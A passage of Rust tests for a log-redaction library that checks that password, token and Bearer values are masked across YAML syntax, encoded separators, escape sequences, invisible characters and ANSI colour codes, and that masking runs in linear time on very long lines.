    let quoted = "password='a' ".repeat(5_000 * k);
    let tagged = "password:!".repeat(4_000 * k) + &"\\t".repeat(20_000 * k);
    let (lines_after, blanks) = ("\n".repeat(50_000 * k), " ".repeat(50_000 * k));
    lines.extend([
        format!("{block}{lines_after}"),
        format!("{block}{blanks}"),
        format!("{{\"m\":\"{quoted}\"{blanks}}}"),
        format!("{{\"m\":\"{tagged}\"}}"),
        block,
    ]);
    lines
}

/// Once a text has cost too many reads, what's left of it is masked and no secret in it shows.
#[test]
fn a_text_read_too_often_masks_its_rest() {
    // Past the limit a pair's value takes the rest of the text.
    for rest in [
        "password=hunter2 plain",
        "name=\"password\" value=\"hunter2\" plain",
        "password: \"a\nhunter2\"\nplain",
        "password: ( hunter2) plain",
        "{\"password\":\"hunter2\"}\nplain\n",
    ] {
        for (times, kept) in [(8, true), (2_000, false)] {
            let out = masked(&format!("{}\n{rest}", "password: | # ".repeat(times)));
            assert!(!out.contains("hunter2"), "{out}");
            assert_eq!(out.contains("plain"), kept, "{rest} after {times}: {out}");
        }
    }
    // A command's value takes the rest of its line, and never the next line.
    for (head, unit, rest) in [
        (
            "{\"m\":\"ConvertTo-SecureString ",
            "\\' ",
            "ConvertTo-SecureString 'hunter2' -Force",
        ),
        ("", "--x [REDACTED]\u{201e} ", "--password hunter2 -Force"),
    ] {
        for (times, kept) in [(8, true), (2_000, false)] {
            let out = masked(&format!("{head}{}\n{rest}\nplain", unit.repeat(times)));
            assert!(
                !out.contains("hunter2") && out.ends_with("\nplain"),
                "{out}"
            );
            assert_eq!(out.contains("-Force"), kept, "{unit} {times} times: {out}");
        }
    }
    // Blanks after a string are read once, however many values the string holds.
    let kept = [
        ("password='a' ", 64, " ", 384),
        ("password: 'p4ss' ", 32, " ", 1024),
        ("password: 'p4ss' ", 32, "\n", 1024),
        ("password: 'p4ss' ", 32, "\t", 1024),
    ]
    .map(|(cred, creds, blank, blanks)| {
        let (creds, blanks) = (cred.repeat(creds), blank.repeat(blanks));
        let row = format!("{{\"m\":\"{creds}\"{blanks},\"status\":\"OK\"}},");
        let out = masked(&format!("[{}0]", row.repeat(900)));
        assert!(!out.contains("p4ss"), "{blanks:?}");
        out.matches("OK").count()
    });
    assert_eq!(kept, [900; 4]);
}

/// The limit is exact, and neither it nor the count wraps on the longest text a `usize` holds.
#[test]
fn the_limit_on_reading_ahead_never_wraps() {
    let longest = (usize::MAX - 4096) / 16;
    for len in [0, 1, longest - 1, longest] {
        let most = 16 * len + 4096;
        assert!(
            !Ahead(most).spent(len) && Ahead(most + 1).spent(len),
            "{len}"
        );
    }
    for len in [longest + 1, usize::MAX] {
        assert!(
            !Ahead(usize::MAX - 1).spent(len) && Ahead(usize::MAX).spent(len),
            "{len}"
        );
    }
    let mut ahead = Ahead(usize::MAX - 1);
    ahead.read(2);
    assert_eq!(ahead.0, usize::MAX);
}

/// The user-space instructions `scan` runs on `line`, or why none were counted.
fn instructions(scan: fn(&str), line: &str) -> Result<u64, String> {
    grippo_testkit::instructions::user_instructions(|| scan(std::hint::black_box(line)))
}

/// How a scan's instructions grow from a line to four times the line.
enum Growth {
    /// The last row's net counts, as `1x=<n> 4x=<n>`.
    Linear(String),
    /// The first row past five times, net of the row's empty form.
    Faster(String),
    /// No full count: the kernel refused the counter or it ran part-time.
    Uncounted(String),
}

/// Linear work takes four times the instructions on four times the line,
/// quadratic sixteen, so past five is [`Growth::Faster`].
fn growth(scan: fn(&str), rows: &[(String, String, String)]) -> Growth {
    let counted = || -> Result<Growth, String> {
        let mut last = String::new();
        for (empty, once, four) in rows {
            // The first call builds the lazy statics, which no count should hold.
            scan(empty);
            let base = instructions(scan, empty)?;
            let once_net = instructions(scan, once)?.saturating_sub(base);
            let four_net = instructions(scan, four)?.saturating_sub(base);
            if four_net > 5 * once_net + 10_000 {
                let head = &once[..once.len().min(20)];
                return Ok(Growth::Faster(format!(
                    "{head}: {once_net} instructions, 4x {four_net}"
                )));
            }
            last = format!("1x={once_net} 4x={four_net}");
        }
        Ok(Growth::Linear(last))
    };
    counted().unwrap_or_else(Growth::Uncounted)
}

/// Reads the rest of the line from every 64th byte: quadratic work.
fn rescans(line: &str) {
    let bytes = line.as_bytes();
    for from in (0..bytes.len()).step_by(64) {
        std::hint::black_box(memchr::memchr(0xFF, &bytes[from..]));
    }
}

/// Units a long line repeats to make one stretch be read once for each: values walked to the end
/// of the text and then cut short, and commands that each look back for a piped literal.
const REREAD: [&str; 5] = [
    r"DE89passwordpasswordpassword\u0022Set-Cookie:PWD=",
    r"Illegal_header_value_b'password=Set-Cookie:password\u0022passwdpasswordmysqldump",
    r"ENC[Set-Cookie:password\u0022='password=passwordpassword",
    r"4111\u0022Set-Cookie:password0password='x'passwordtoken=",
    "||||ConvertTo-SecureString",
];

/// [`REREAD`] units cut at a written line break, so inside a string.
const QUOTED_REREAD: [&str; 5] = [
    r"Cookie: a=1 b\n",
    r#"Cookie:a=b\"\"\n "#,
    r"token=a\n",
    r"A_TOKEN=aaaaaaaa1111\n",
    r"token=1 2\n",
];

#[test]
fn a_long_line_is_masked_in_linear_time() {
    // Each scan counted on its own, so a linear one can't hide a quadratic one.
    let scans: [fn(&str); 3] = [
        |line| {
            let _ = mask_url_userinfo(line, MASK, true);
        },
        |line| {
            let _ = mask_url_userinfo(line, MASK, false);
        },
        |line| {
            let _ = masked(line);
        },
    ];
    let every = |k: usize| {
        let reread = REREAD.map(|unit| unit.repeat(2_000 * k));
        let quoted = QUOTED_REREAD.map(|unit| format!("msg=\"{}\"", unit.repeat(2_000 * k)));
        long_lines(k).into_iter().chain(reread).chain(quoted)
    };
    let rows: Vec<(String, String, String)> = every(0)
        .zip(every(1))
        .zip(every(4))
        .map(|((empty, once), four)| (empty, once, four))
        .collect();
    // A quadratic scan still passes the time ceiling below on these lengths,
    // so an uncounted run skips only the linearity check.
    let checked = match growth(rescans, &rows[..1]) {
        // A counter that can't see known quadratic work can't vouch for the scans.
        Growth::Linear(counts) => Err(format!(
            "counter self-check failed: rescans {counts} (expected over 5x+10000), \
             linearity not checked this run"
        )),
        Growth::Uncounted(why) => Err(why),
        Growth::Faster(control) => {
            eprintln!("quadratic check: {control}");
            scans
                .iter()
                .enumerate()
                .try_for_each(|(i, &scan)| match growth(scan, &rows) {
                    Growth::Linear(_) => Ok(()),
                    Growth::Faster(row) => panic!("scan {i} isn't linear on {row}"),
                    Growth::Uncounted(why) => Err(why),
                })
        }
    };
    match checked {
        Ok(()) => eprintln!("checked linearity by user-space instruction count"),
        Err(why) => eprintln!("skipped the linearity check: {why}"),
    }
    let ceiling = Duration::from_secs(60);
    for (_, _, four) in &rows {
        for (i, &scan) in scans.iter().enumerate() {
            let started = Instant::now();
            scan(four);
            let took = started.elapsed();
            assert!(took < ceiling, "scan {i} of {} took {took:?}", &four[..20]);
        }
    }
}

#[test]
fn a_dump_of_variables_in_a_string_masks_each_value_and_keeps_the_rest() {
    let pairs = |value: &str| {
        let pairs = (0..200).map(|i| format!("SERVICE{i}_TOKEN={value}"));
        pairs.collect::<Vec<_>>().join(r"\n")
    };
    let line = |body: String| format!(r#"msg="{body}" status=200 user=alice"#);
    let dump = line(pairs("abcdefgh12345") + r"\n");
    assert_eq!(masked(&dump), line(pairs(MASK)));
    let later = format!(
        "\"{}\"\nname={} bar; value=hunter2xyz; name=AdminPassword",
        r"token=a\n".repeat(86),
        "f".repeat(1_000)
    );
    assert!(!masked(&later).contains("hunter2xyz"));
}

/// `name_match` with every term tried, no index by last byte.
fn every_term(matcher: &CredentialMatcher, name: &str) -> NameMatch {
    every_spelled(matcher, &joined_words(name))
}

/// [`every_term`] over words already spelled.
fn every_spelled(matcher: &CredentialMatcher, spelled: &str) -> NameMatch {
    if matcher.keeps(spelled) {
        return NameMatch::None;
    }
    let mut found = NameMatch::None;
    let mut stem = spelled;
    for _ in 0..MAX_STRIPPED {
        let bytes = stem.as_bytes();
        for term in &matcher.terms {
            let long = term.len() >= SUFFIX_MIN;
            if ends_with_term(bytes, term.as_bytes(), long) {
                return NameMatch::Term;
            }
            if let Some(singular) = bytes.strip_suffix(b"s")
                && ends_with_term(singular, term.as_bytes(), long)
            {
                if long {
                    return NameMatch::Term;
                }
                found = NameMatch::Plural;
            }
        }
        match strip_last_word(stem) {
            Some(shorter) => stem = shorter,
            None => break,
        }
    }
    if found == NameMatch::None && matcher.holds_anywhere(spelled) {
        return NameMatch::Term;
    }
    found
}

#[test]
fn the_term_index_names_what_trying_every_term_names() {
    let matcher = CredentialMatcher::default_terms();
    let mut spellings = Spellings::default();
    let mut counts = [0_usize; 3];
    let fronts = ["", "db_", "x", "max", "PG"];
    let backs = ["", "s", "es", "_v2", "_value", "_2", "Hash", "_", "x"];
    let plain = [
        "bypass", "tokens", "keys", "status", "bytes", "path", "", "_", "s",
    ];
    let terms = SENSITIVE_FIELDS.iter().chain(&plain);
    for term in terms {
        for front in fronts {
            for back in backs {
                let name = format!("{front}{term}{back}");
                let got = matcher.name_match(&name, "", &mut spellings);
                assert_eq!(got, every_term(matcher, &name), "{name}");
                counts[got as usize] += 1;
            }
        }
    }
    assert!(counts.iter().all(|&n| n > 20), "{counts:?}");
}

/// Whether the key at `start..key_end`, its separator found past the gap after
/// it, sits in a quoted string that is the key, as [`next_head`] reads it.
fn in_key_string(text: &str, from: usize, start: usize, key_end: usize, sep: Separator) -> bool {
    let gap: fn(char) -> bool = match sep {
        Separator::Colon => is_colon_gap,
        Separator::Equals => is_gap,
    };
    let at = scan_until(text, key_end, |c| !gap(c));
    let bytes = text.as_bytes();
    separator_len(bytes, at, sep).is_some_and(|len| {
        let after = at
            + len
            + bytes[at + len..]
                .iter()
                .take_while(|&&b| matches!(b, b' ' | b'\t'))
                .count();
        matches!(bytes.get(after), Some(b'"' | b'\'' | b'\\' | 0x80..))
            && in_quoted_key(text, from, start, after)
    })
}

/// A plain `next_head`: every word forward, each tried for a separator after
/// it.
fn next_head_by_words(text: &str, from: usize, separator: Separator) -> Option<Head> {
    let gap: fn(char) -> bool = match separator {
        Separator::Colon => is_colon_gap,
        Separator::Equals => is_gap,
    };
    let mut start = from;
    while let Some(c) = text.get(start..).and_then(|rest| rest.chars().next()) {
        // The two hex digits of an escaped separator, as in `%3D` and `%253D`, are no key.
        let coded = text[..start].ends_with('%') || text[..start].ends_with("%25");
        if coded && text.get(..start + 2).is_some_and(break_before) {
            start += 2;
            continue;
        }
        let after_key = text[..start].chars().next_back().is_some_and(is_key_char)
            && !break_before(&text[..start]);
        if after_key || !is_key_char(c) {
            start += c.len_utf8();
            continue;
        }
        let run = scan_until(text, start, |c| !is_key_char(c)) - start;
        // What trails the key before its separator is a gap, not part of the key,
        // unless a quote follows, which ends the key where it stands.
        let quoted = text[start + run..]
            .chars()
            .next()
            .is_some_and(is_closing_quote);
        let key_end = if quoted {
            start + run
        } else {
            start + text[start..start + run].trim_end_matches(gap).len()
        };
        if key_end == start {
            start += run;
            continue;
        }
        if let Some(end) = separator_end(text, start, key_end, separator)
            && (quoted || !in_key_string(text, from, start, key_end, separator))
        {
            return Some(Head {
                start,
                key_end,
                end,
                name: (start, key_end),
                quoted: start,
                escaped: false,
            });
        }
        start = key_end;
    }
    None
}

const HEAD_ALPHABET: &[&str] = &[
    "a",
    "key",
    "b1",
    "_",
    "-",
    ".",
    ":",
    "::",
    "=",
    "==",
    "=>",
    " ",
    "\t",
    "\"",
    "'",
    "\u{a0}",
    "\u{1c}",
    "é",
    "\n",
    ",",
    "{",
    "\u{202f}",
    "\u{201d}",
    "\u{201c}",
    "\u{5bc6}",
    "\u{662}",
    "\u{ff1a}",
    "\u{ff1d}",
    ":=",
    "::=",
    "%3D",
    "%3a",
    "%253D",
    "\\u0061",
    "\\u00",
    "u0061",
    "\u{200b}",
    "\x1b[0m",
    "\x1b[3",
    "m",
    "\x1b[K",
    "\\u001b[1m",
];

proptest::proptest! {
    #![proptest_config(proptest::prelude::ProptestConfig::with_cases(20_000))]

    /// A key found from its separator is the key found by reading every word,
    /// unless no word ends it, where it is a quoted string to read whole.
    #[test]
    fn a_head_read_back_from_its_separator_is_the_one_read_forward(
        parts in proptest::collection::vec(proptest::sample::select(HEAD_ALPHABET.to_vec()), 0..24)
    ) {
        let text = parts.concat();
        for from in (0..=text.len()).filter(|&i| text.is_char_boundary(i)) {
            for separator in [Separator::Colon, Separator::Equals] {
                let head = next_head(&text, from, separator);
                if let Some(h) = head.filter(|h| h.start == h.key_end) {
                    proptest::prop_assert!(
                        h.quoted < h.start
                            && text[..h.quoted]
                                .chars()
                                .next_back()
                                .is_some_and(|c| {
                                    ['"', '\'', '\u{201c}', '\u{201d}'].iter().any(|&q| pairs(c, q))
                                }),
                        "{:?} from {} {:?}", text, from, separator
                    );
                    continue;
                }
                let found = head.map(|h| (h.start, h.key_end, h.end));
                let by_words =
                    next_head_by_words(&text, from, separator).map(|h| (h.start, h.key_end, h.end));
                proptest::prop_assert_eq!(found, by_words, "{:?} from {} {:?}", text, from, separator);
            }
        }
    }
}

/// A separator written full-width, small, URL-encoded, as `=>` or as `:=`
/// holds a key and its value together as `:` and `=` do, and `==` still compares.
/// A YAML block, tag or anchor after a credential key masks with its value.
#[test]
fn a_yaml_block_tag_or_anchor_masks_with_its_value() {
    let wrong = [
        (
            "password: |\n  hunter2xyz\nnext: 1",
            format!("password: {MASK}\nnext: 1"),
        ),
        (
            "password: >-\n  hunter2xyz\n\n  more\nnext: 1",
            format!("password: {MASK}\nnext: 1"),
        ),
        (
            "  password: |2\r\n    hunter2xyz\r\n  next: 1",
            format!("  password: {MASK}\r\n  next: 1"),
        ),
        (
            "password: | # pem\n  hunter2xyz",
            format!("password: {MASK}"),
        ),
        ("password: !!str hunter2xyz", format!("password: {MASK}")),
        (
            "password: &anchor hunter2xyz next",
            format!("password: {MASK} next"),
        ),
        (
            "password: &a !!str \"hunter2xyz\"",
            format!("password: {MASK}"),
        ),
        ("password: &a |\n  hunter2xyz", format!("password: {MASK}")),
        // A tab separates a property from its value as a space does.
        (
            "password: !!str\t\"hunter2xyz\"",
            format!("password: {MASK}"),
        ),
        (
            "password: &anchor\thunter2xyz next",
            format!("password: {MASK} next"),
        ),
        (
            "- password: |\n    hunter2xyz\n  username: alice",
            format!("- password: {MASK}\n  username: alice"),
        ),
        (
            "-   password: >\n      hunter2xyz\n    username: alice",
            format!("-   password: {MASK}\n    username: alice"),
        ),
        (
            "password: !!str\n  hunter2xyz\nnext: 1",
            format!("password: {MASK}\nnext: 1"),
        ),
        (
            "password: &db_pw\n  hunter2xyz\nnext: 1",
            format!("password: {MASK}\nnext: 1"),
        ),
        (
            "msg=\"password: |\n  hunter2xyz\" other=\"visible\"",
            format!("msg=\"password: {MASK}\" other=\"visible\""),
        ),
        (
            "msg=\"password: !!str\n  hunter2xyz\" other=\"visible\"",
            format!("msg=\"password: {MASK}\" other=\"visible\""),
        ),
        (
            "msg=\"password: !!str\" other=\"visible\"",
            format!("msg=\"password: {MASK}\" other=\"visible\""),
        ),
        // A header with text after it, or no line indented under it, is a value.
        ("password: | x", format!("password: {MASK} x")),
        ("password: |\nnext: 1", format!("password: {MASK}\nnext: 1")),
        ("password: & x", format!("password: {MASK} x")),
        // A quote after a tag or anchor that never closes runs as it does with none.
        ("password: !!str \"hunter2xyz", format!("password: {MASK}")),
        (
            "password: &anchor \"hunter2xyz",
            format!("password: {MASK}"),
        ),
        (
            "password: &a !!str 'hunter 2xyz",
            format!("password: {MASK}"),
        ),
        (
            "password: !!str \"hunter2xyz\nnext: 1",
            format!("password: {MASK}"),
        ),
        (
            "password: \"hunter2xyz\nnext: 1",
            format!("password: \"{MASK}\""),
        ),
    ]
    .into_iter()
    .filter_map(|(text, want)| {
        let got = masked(text);
        (got != want).then(|| format!("{text:?}: {got:?}"))
    })
    .collect::<Vec<_>>();
    assert!(wrong.is_empty(), "{wrong:#?}");
}

#[test]
fn a_separator_in_another_form_holds_the_key_and_value_together() {
    let rows: Vec<(&str, String)> = vec![
        (
            "password\u{ff1a}hunter2Zx9 end",
            format!("password\u{ff1a}{MASK} end"),
        ),
        (
            "password \u{ff1a} hunter2Zx9 end",
            format!("password \u{ff1a} {MASK} end"),
        ),
        (
            "password\u{ff1d}hunter2Zx9 end",
            format!("password\u{ff1d}{MASK} end"),
        ),
        (
            "password => hunter2Zx9 end",
            format!("password => {MASK} end"),
        ),
        ("password=>hunter2Zx9 end", format!("password=>{MASK} end")),
        // A bare word after another `=>` is a key.
        (
            "x => passwd => hunter2Zx9 end",
            format!("x => passwd => {MASK} end"),
        ),
        (
            "i=> db_password => hunter2Zx9 end",
            format!("i=> db_password => {MASK} end"),
        ),
        (
            "{\"password\" => \"hunter2Zx9\"}",
            format!("{{\"password\" => \"{MASK}\"}}"),
        ),
        (
            "password := hunter2Zx9 end",
            format!("password := {MASK} end"),
        ),
        ("password:=hunter2Zx9 end", format!("password:={MASK} end")),
        (
            "password ::= hunter2Zx9 end",
            format!("password ::= {MASK} end"),
        ),
        (
            "password::=hunter2Zx9 end",
            format!("password::={MASK} end"),
        ),
        (
            "password%3Dhunter2Zx9&x=1",
            format!("password%3D{MASK}&x=1"),
        ),
        (
            "password%3dhunter2Zx9 end",
            format!("password%3d{MASK} end"),
        ),
        (
            "password%3Ahunter2Zx9 end",
            format!("password%3A{MASK} end"),
        ),
        (
            "next=/login%3Fpassword%3Dhunter2%26user%3Dbob",
            format!("next=/login%3Fpassword%3D{MASK}"),
        ),
        // A key after an escaped separator is a key.
        (
            "cfg%3Apassword%3Ahunter2Zx9 end",
            format!("cfg%3Apassword%3A{MASK} end"),
        ),
        (
            "a%3Dpassword%3Dhunter2Zx9 end",
            format!("a%3Dpassword%3D{MASK} end"),
        ),
        // A URL held in a URL's parameter is encoded twice.
        (
            "GET /a?next=%252Fcb%253Faccess_token%253Dhunter2Zx9 HTTP/1.1",
            format!("GET /a?next=%252Fcb%253Faccess_token%253D{MASK} HTTP/1.1"),
        ),
        (
            "GET /a?sig%3Dhunter2Zx9&x=1",
            format!("GET /a?sig%3D{MASK}&x=1"),
        ),
        (
            "GET /a?next=%252Fcb%253Ftoken%253dhunter2Zx9 HTTP/1.1",
            format!("GET /a?next=%252Fcb%253Ftoken%253d{MASK} HTTP/1.1"),
        ),
        (
            "password%253ahunter2Zx9 end",
            format!("password%253a{MASK} end"),
        ),
        (
            "x%253D1%2526pin%253A4071 end",
            format!("x%253D1%2526pin%253A{MASK} end"),
        ),
    ];
    for (text, want) in rows {
        assert_eq!(masked(text), want, "{text:?}");
    }
    for text in [
        "password == hunter2Zx9",
        "password==hunter2Zx9",
        "100%3D done",
        "100%253D done",
        "next=%252Fdocs%253Fpage%253D2",
        "keep%3A going",
        "user\u{ff1a}alice",
    ] {
        assert_eq!(masked(text), text);
    }
}

/// A string printed in quotes writes a line break as `\n`, whose letter sits
/// against the name after it.
#[test]
fn a_name_straight_after_an_escape_reads_as_it_does_after_a_blank() {
    let escapes = [
        r"\n", r"\r", r"\t", r"\f", r"\b", r"\r\n", r"\\n", r"\\t", r"\x0a", r"\\x0a", r"\u000a",
        r"\u0026", "%0A", "%26",
    ];
    let after = |lead: &str, gap: &str, pair: &str| {
        let out = masked(&format!("{lead}{gap}{pair}"));
        assert!(!out.contains("hunter2"), "{gap:?} {pair:?}: {out:?}");
        assert_eq!(masked(&out), out, "{gap:?} {pair:?}");
        out[lead.len() + gap.len()..].to_owned()
    };
    for name in SENSITIVE_FIELDS.iter().chain(&["API Key", "user[pin]"]) {
        let pairs = [
            format!("{name}: hunter2"),
            format!(r#"\"{name}\": \"hunter2\""#),
            format!("{name}=hunter2"),
            format!("{name}= hunter2 x"),
        ];
        // Words set apart make a name before `:` alone.
        let kinds = if name.contains(' ') { 2 } else { 4 };
        for pair in &pairs[..kinds] {
            // `%26` starts a key before `=` alone.
            for gap in escapes
                .iter()
                .filter(|gap| !gap.starts_with('%') || pair.contains('='))
            {
                for (lead, close) in [("m=\"a=b", "\""), ("m='a=b", "'"), ("a=b", "")] {
                    let pair = format!("{pair}{close}");
                    assert_eq!(
                        after(lead, gap, &pair),
                        after(lead, " ", &pair),
                        "{gap:?} {pair:?}"
                    );
                }
            }
        }
    }
    // The digit of a `\0` joins the name.
    for name in SENSITIVE_FIELDS {
        let out = masked(&format!("m=\"a=b\\0{name}=hunter2\""));
        assert!(!out.contains("hunter2"), "{out}");
    }
    // The letter counts where it spells a name with what follows it.
    for text in [
        r"C:\new\token=hunter2",
        r"C:\\new\\token=hunter2",
        // A path in a CSV cell, and one in quotes in a JSON string, is no JSON.
        r#"7,"C:\new\token=hunter2",ok"#,
        r#"{"m":"ran \"C:\\new\\token=hunter2\""}"#,
        // So is a cell after JSON on its line, and a value a `\t` and a dash sit in.
        r#"{"a":1}, "password=abc\temphunter2""#,
        r#"{"a":1}, "https://u:p\temphunter2@h.example.com""#,
        r#"msg="password=abc\t-hunter2""#,
        r#"msg="https://u:p\t-hunter2@h.example.com""#,
    ] {
        assert!(!masked(text).contains("hunter2"), "{text:?}");
    }
    for text in [
        r"C:\temp\pin.txt: read",
        r"open C:\new\nauthor: bob",
        r"a\nbypass: no",
        r"a\nspin: 3",
        r"a\ntokens: 512",
        r"C:\repos\tpinned: 4",
        r"log\nDid not pass: quality",
    ] {
        assert_eq!(masked(text), text);
    }
}

/// `bearer` before a separator on its own names a value as any pair's name does.
#[test]
fn a_bearer_set_apart_from_its_separator_is_a_pair() {
    for mark in ["=", ":", "=>", ":=", " =", " :", " =>", " :="] {
        for (value, want) in [
            ("hunter2xyz ok", format!("{MASK} ok")),
            ("\"hunter2 xyz\" ok", format!("\"{MASK}\" ok")),
            ("'hunter2 xyz' ok", format!("'{MASK}' ok")),
        ] {
            let want = format!("Bearer{mark} {want}");
            assert_eq!(masked(&format!("Bearer{mark} {value}")), want);
            assert_eq!(masked(&want), want);
        }
    }
}

/// A bare value in a string ends at an escaped line break with a pair after it,
/// as it does at a real one, so the next credential is read.
#[test]
fn a_bare_value_in_a_string_ends_at_a_written_line_break_before_a_pair() {
    for (text, want) in [
        (
            r#"e="token: AAA\npin: BBB""#,
            format!(r#"e="token: {MASK}\npin: {MASK}""#),
        ),
        (
            r#"e="token: AAA\r\npin: BBB c""#,
            format!(r#"e="token: {MASK}\npin: {MASK} c""#),
        ),
        (
            r#"e="token: AAA\tpin=BBB""#,
            format!(r#"e="token: {MASK}\tpin={MASK}""#),
        ),
        (
            r#"e="token=AAA\npin: BBB""#,
            format!(r#"e="token={MASK}\npin: {MASK}""#),
        ),
        (
            r#"e="token=AAA\nuser=bob""#,
            format!(r#"e="token={MASK}\nuser=bob""#),
        ),
        (
            r#"e="token: AAA\n  pin: BBB""#,
            format!(r#"e="token: {MASK}\n  pin: {MASK}""#),
        ),
        (
            r#"{"m":"e=\"token: AAA\\npin: BBB\""}"#,
            format!(r#"{{"m":"e=\"token: {MASK}\\npin: {MASK}\""}}"#),
        ),
        // No pair follows, so the value holds what a path or a password holds.
        (
            r#"e="password: C:\new\temp x""#,
            format!(r#"e="password: {MASK} x""#),
        ),
        (
            r#"e="password: C:\\new\\temp x""#,
            format!(r#"e="password: {MASK} x""#),
        ),
        (
            r#"e="password=ab\new9x""#,
            format!(r#"e="password={MASK}""#),
        ),
        (
            r#"e="secret: QUJD\nREVG=""#,
            format!(r#"e="secret: {MASK}""#),
        ),
        (
            r#"e="secret: QUJD\nREVG=\nx""#,
            format!(r#"e="secret: {MASK}""#),
        ),
        (
            r#"e="secret: QUJD\nREVG==""#,
            format!(r#"e="secret: {MASK}""#),
        ),
        // `\\n` writes a `\` and an `n`, not a line break.
        (
            r#"{"msg":"password=abc\\npart=xyz"}"#,
            format!(r#"{{"msg":"password={MASK}"}}"#),
        ),
        // Outside a string the backslash is the value's own.
        (r"password: C:\new:x", format!("password: {MASK}")),
        (r"api_key=\\srv\name=x y", format!("api_key={MASK} y")),
    ] {
        assert_eq!(masked(text), want, "{text}");
        assert_eq!(masked(&want), want, "{text}");
    }
}

/// A caller's mask is escaped as it's written, so the text it leaves can close
/// the string holding a flag before the place the flag's value is read from.
#[test]
fn a_mask_holding_a_quote_panics_no_later_pass() {
    for (text, secret) in [
        (
            "\\\"ConvertTo-SecureString -P \\\"illegal header value '",
            "illegal",
        ),
        (
            " ?sig=ConvertTo-SecureString \"msg\":\"\\\"\u{201c}]xillegal header value b'api_key: \u{201c}\"\"password=&",
            "password=&",
        ),
    ] {
        for mask in ["[M]", "a\"b", "a\\b", "\"", "\\", "a'b", "a\\'b"] {
            let out = mask_text(text, CredentialMatcher::default_terms(), mask);
            assert!(!out.contains(secret), "{mask:?}: {out}");
        }
    }
}

/// Characters that print nothing, inside a key or a value, hold it together in text.
#[test]
fn zero_width_and_bidi_characters_inside_a_key_or_a_value_do_not_split_it() {
    let ignorable = [
        '\u{200b}', '\u{200c}', '\u{200d}', '\u{200e}', '\u{200f}', '\u{202a}', '\u{202b}',
        '\u{202c}', '\u{202d}', '\u{202e}', '\u{2066}', '\u{2067}', '\u{2068}', '\u{2069}',
        '\u{ad}',
    ];
    for c in ignorable {
        for text in [
            format!("pass{c}word=hunter2 next"),
            format!("pass{c}word: hunter2 next"),
            format!("{{\"pass{c}word\": \"hunter2\"}}"),
        ] {
            let out = masked(&text);
            assert!(!out.contains("hunter2"), "{c:?}: {out:?}");
            assert!(out.contains(MASK), "{c:?}: {out:?}");
        }
        for (text, want) in [
            (
                format!("password=hun{c}ter2 next"),
                format!("password={MASK} next"),
            ),
            (
                format!("password: hun{c}ter2 next"),
                format!("password: {MASK} next"),
            ),
            (
                format!("password=hunter2{c} next"),
                format!("password={MASK} next"),
            ),
        ] {
            assert_eq!(masked(&text), want, "{c:?}: {text:?}");
        }
    }
}

/// An ANSI colour sequence between a key and its value, inside the key or
/// closing the value leaves the value masked, and the sequence stays in the
/// text. The first two rows are the pairs structlog's `ConsoleRenderer` and
/// tracing-subscriber's default format write with colour on: structlog's
/// `KeyValueColumnFormatter` in
/// <https://github.com/hynek/structlog/blob/main/src/structlog/dev.py> and
/// `DefaultVisitor::record_debug` in
/// <https://github.com/tokio-rs/tracing/blob/master/tracing-subscriber/src/fmt/format/mod.rs>.
#[test]
fn ansi_colour_sequences_around_a_key_and_value_do_not_hide_the_value() {
    for (text, want) in [
        (
            "\x1b[36mpassword\x1b[0m=\x1b[35mhunter2\x1b[0m \x1b[36muser\x1b[0m=\x1b[35malice\x1b[0m"
                .to_owned(),
            format!(
                "\x1b[36mpassword\x1b[0m=\x1b[35m{MASK}\x1b[0m \x1b[36muser\x1b[0m=\x1b[35malice\x1b[0m"
            ),
        ),
        (
            "\x1b[3mpassword\x1b[0m\x1b[2m=\x1b[0m\"hunter2\" \x1b[3muser\x1b[0m\x1b[2m=\x1b[0m\"alice\""
                .to_owned(),
            format!(
                "\x1b[3mpassword\x1b[0m\x1b[2m=\x1b[0m\"{MASK}\" \x1b[3muser\x1b[0m\x1b[2m=\x1b[0m\"alice\""
            ),
        ),
        (
            "password=\x1b[31mhunter2\x1b[0m".to_owned(),
            format!("password=\x1b[31m{MASK}\x1b[0m"),
        ),
        (
            "password: \x1b[31mhunter2\x1b[0m\x1b[1m, user: bob".to_owned(),
            format!("password: \x1b[31m{MASK}\x1b[0m\x1b[1m, user: bob"),
        ),
        // A coloured scheme still reads as one, so the credentials after it are masked.
        (
            "token=Bearer\x1b[0m secret123 next".to_owned(),
            format!("token={MASK} next"),
        ),
        (
            "token=\x1b[1mBearer\x1b[0m secret123\x1b[0m next".to_owned(),
            format!("token=\x1b[1m{MASK}\x1b[0m next"),
        ),
        // A colour sequence inside the value is part of it.
        (
            "password=hun\x1b[1mter2\x1b[0m next".to_owned(),
            format!("password={MASK}\x1b[0m next"),
        ),
        (
            "password\x1b[0m=\x1b[31mhunter2\x1b[0m next".to_owned(),
            format!("password\x1b[0m=\x1b[31m{MASK}\x1b[0m next"),
        ),
        (
            "\x1b[1;31mpassword\x1b[0m: \x1b[33mhunter2\x1b[0m".to_owned(),
            format!("\x1b[1;31mpassword\x1b[0m: \x1b[33m{MASK}\x1b[0m"),
        ),
        (
            "password\x1b[0m\x1b[1m = \x1b[0m\x1b[32mhunter2 next".to_owned(),
            format!("password\x1b[0m\x1b[1m = \x1b[0m\x1b[32m{MASK} next"),
        ),
        // `grep --color` colours what it finds, part of a name or value included.
        (
            "pass\x1b[1mword=hunter2 next".to_owned(),
            format!("pass\x1b[1mword={MASK} next"),
        ),
        (
            "\x1b[2mpa\x1b[0mss\x1b[0mword\x1b[0m: hunter2 next".to_owned(),
            format!("\x1b[2mpa\x1b[0mss\x1b[0mword\x1b[0m: {MASK} next"),
        ),
        (
            "password=caf\u{e9}\x1b[0mhunter2 next".to_owned(),
            format!("password={MASK} next"),
        ),
        (
            "postgres://svc:\x1b[31mhunter2\x1b[0m@db".to_owned(),
            format!("postgres://svc:\x1b[31m{MASK}\x1b[0m@db"),
        ),
    ] {
        assert_eq!(masked(&text), want, "{text:?}");
    }
    // Any complete control sequence is skipped as a colour is: an erase, and a JSON-escaped one.
    for (text, want) in [
        (
            "password\x1b[2K=hunter2".to_owned(),
            format!("password\x1b[2K={MASK}"),
        ),
        (
            "password=\x1b[01;31m\x1b[Khunter2\x1b[m\x1b[K next".to_owned(),
            format!("password=\x1b[01;31m\x1b[K{MASK}\x1b[m\x1b[K next"),
        ),
        (
            r#"{"msg":"\u001b[36mpassword\u001b[0m=\u001b[35mhunter2\u001b[0m"}"#.to_owned(),
            format!(r#"{{"msg":"\u001b[36mpassword\u001b[0m=\u001b[35m{MASK}\u001b[0m"}}"#),
        ),
    ] {
        assert_eq!(masked(&text), want, "{text:?}");
    }
    // An ESC with no complete sequence after it is no gap.
